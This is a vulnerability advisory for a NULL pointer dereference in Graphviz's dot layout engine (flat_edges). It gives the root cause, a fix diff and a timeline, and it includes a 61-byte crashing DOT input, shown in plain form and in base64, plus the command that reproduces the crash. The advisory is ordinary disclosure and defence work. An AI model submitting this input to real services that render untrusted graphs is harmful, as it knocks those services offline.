# Graphviz: NULL Pointer Dereference in `flat_edges()` Rank 0 Loop

- **Advisory ID:** MCSAID-2025-025
- **CVE ID:** [CVE-2025-71489](https://www.cve.org/CVERecord?id=CVE-2025-71489)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 5.5 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H)
- **CVSS 4.0:** 6.8 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** NULL pointer dereference leading to denial of service
- **Current state:** Fix released by vendor in Graphviz 16.1.3
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-476: NULL Pointer Dereference](https://cwe.mitre.org/data/definitions/476.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.3 contains a NULL pointer dereference in the flat edge handling of the `dot` layout engine. `flat_edges()` (`lib/dotgen/flat.c`) iterates over the nodes of rank 0 until it finds a NULL entry, assuming that the rank's node array is always a NULL-terminated list. For graphs that combine clusters, nested subgraphs and `nslimit1=0`, the node array of rank 0 is itself NULL, and reading its first element crashes the process.

A 61-byte DOT file is sufficient to crash `dot` and applications that lay out graphs through `libgvc`.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.3 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.3 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.3 as affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can crash the process. For the `dot` command line tool this aborts the rendering job; for applications that perform layout in-process through `libgvc`, the whole application terminates. The result is a denial of service. The fault is a read through a NULL pointer, so no memory corruption or information disclosure is expected from this issue.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is 61 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

Before processing labeled flat edges, `flat_edges()` scans the nodes of rank 0 to decide whether an additional rank has to be created. The scan is entered when rank 0 has flat edges or when the graph has clusters:

`lib/dotgen/flat.c` ([Graphviz 16.1.2, lines 276–294](https://gitlab.com/graphviz/graphviz/-/blob/16.1.2/lib/dotgen/flat.c#L276-L294)):

```c
    if (GD_rank(g)[0].flat || GD_n_cluster(g) > 0) {
        bool found = false;
        node_t *n;
        for (size_t i = 0; !found && (n = GD_rank(g)[0].v[i]); i++) {
            for (size_t j = 0; !found && (e = ND_flat_in(n).list[j]); j++) {
                if (ED_label(e) && !ED_adjacent(e)) {
                    abomination(g);
                    found = true;
                }
            }
            for (size_t j = 0; !found && j < ND_other(n).size; j++) {
                e = ND_other(n).list[j];
                if (ED_label(e) && !ED_adjacent(e) && aghead(e) != agtail(e)) {
                    abomination(g);
                    found = true;
                }
            }
        }
    }
```

The loop condition `(n = GD_rank(g)[0].v[i])` uses a NULL entry as the end marker instead of comparing `i` with the node count `GD_rank(g)[0].n`. This works as long as `v` points to a NULL-terminated array. In the reported graphs rank 0 has no node array at all (`v == NULL`), so evaluating `v[0]` dereferences a NULL pointer. The block can still be entered in that state, because its condition also holds whenever the graph contains a cluster.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_11.dot`, reported in [#2753](https://gitlab.com/graphviz/graphviz/-/issues/2753)):

```dot
digraph{nslimit1=0subgraph{subgraph cluster{a1->00}0->a1}->0}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_11.dot <<'EOF'
ZGlncmFwaHtuc2xpbWl0MT0wc3ViZ3JhcGh7c3ViZ3JhcGggY2x1c3RlcnthMS0+MDB9MC0+YTF9
LT4wfQ==
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_11.dot
```

### ASan output

```
Warning: syntax ambiguity - badly delimited number '0s' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_11.dot splits into two tokens
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2019113==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000 (pc 0x6062db0bbf17 bp 0x7fff78926870 sp 0x7fff78926830 T0)
==2019113==The signal is caused by a READ memory access.
==2019113==Hint: address points to the zero page.
    #0 0x6062db0bbf17 in flat_edges /htp/graphviz/graphviz-git/lib/dotgen/flat.c:279
    #1 0x6062db09b92a in dot_position /htp/graphviz/graphviz-git/lib/dotgen/position.c:133
    #2 0x6062db06181c in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:319
    #3 0x6062db062896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #4 0x6062db062896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #5 0x6062db196408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #6 0x6062db05f834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #7 0x75b70722a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #8 0x75b70722a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #9 0x6062db05f604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /htp/graphviz/graphviz-git/lib/dotgen/flat.c:279 in flat_edges
==2019113==ABORTING
```

### Additional reproducers

The following reports are tracked under the same CVE record and are resolved by the same fix:

| Issue | ASan summary (as reported) |
|-------|----------------------------|
| [#2753](https://gitlab.com/graphviz/graphviz/-/issues/2753) | `SEGV lib/dotgen/flat.c:279 in flat_edges` |
| [#2754](https://gitlab.com/graphviz/graphviz/-/issues/2754) | `SEGV lib/dotgen/flat.c:279 in flat_edges` |

The input attached to #2754 (`crash_12.dot`) is byte-for-byte identical to the one shown above.

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix bounds the loop by the number of nodes in the rank instead of relying on a terminator:

```diff
--- a/lib/dotgen/flat.c
+++ b/lib/dotgen/flat.c
@@ -262,8 +262,8 @@ int flat_edges(graph_t *g) {
 
   if (GD_rank(g)[0].flat || GD_n_cluster(g) > 0) {
     bool found = false;
-    node_t *n;
-    for (size_t i = 0; !found && (n = GD_rank(g)[0].v[i]); i++) {
+    for (int i = 0; !found && i < GD_rank(g)[0].n; i++) {
+      node_t *const n = GD_rank(g)[0].v[i];
       for (size_t j = 0; !found && (e = ND_flat_in(n).list[j]); j++) {
         if (ED_label(e) && !ED_adjacent(e)) {
           abomination(g);
```

The 16.1.3 changelog lists it as: "Combining clusters, subgraphs, and `nslimit1=0` no longer leads to crashes. #2753, #2754".

- Upstream fix: [`0671a6dd0aac`](https://gitlab.com/graphviz/graphviz/-/commit/0671a6dd0aac39eb482de05dd41d010893498d06) – dotgen flat_edges: fix loop bound
- Released in [Graphviz 16.1.3](https://gitlab.com/graphviz/graphviz/-/releases/16.1.3) (2026-12-06)

---

## Recommendations

- Upgrade to Graphviz 16.1.3 or later, or backport the upstream fix listed above.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issues #2753, #2754)
- 2026-12-05 – Fix committed upstream (`0671a6dd`); issues #2753, #2754 closed
- 2026-12-06 – Graphviz 16.1.3 released with the fix
- 2026-12-17 – CVE-2025-71489 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2753 – AddressSanitizer: SEGV lib/dotgen/flat.c:279 in flat_edges](https://gitlab.com/graphviz/graphviz/-/issues/2753)
- GitLab issue: [#2754 – AddressSanitizer: SEGV lib/dotgen/flat.c:279 in flat_edges](https://gitlab.com/graphviz/graphviz/-/issues/2754)
- Upstream fix: [dotgen flat_edges: fix loop bound](https://gitlab.com/graphviz/graphviz/-/commit/0671a6dd0aac39eb482de05dd41d010893498d06)
- Release: [Graphviz 16.1.3](https://gitlab.com/graphviz/graphviz/-/releases/16.1.3)
- CVE record: [CVE-2025-71489](https://www.cve.org/CVERecord?id=CVE-2025-71489)
- VulnCheck advisory: [Graphviz before 16.1.3 NULL Pointer Dereference via flat_edges Rank 0 Loop](https://www.vulncheck.com/advisories/graphviz-before-16.1.3-null-pointer-dereference-via-flat-edges-rank-0-loop)
- Marlink Cyber Security Advisory: [MCSAID-2025-025](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-025-graphviz-null-pointer-dereference-flat-edges.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
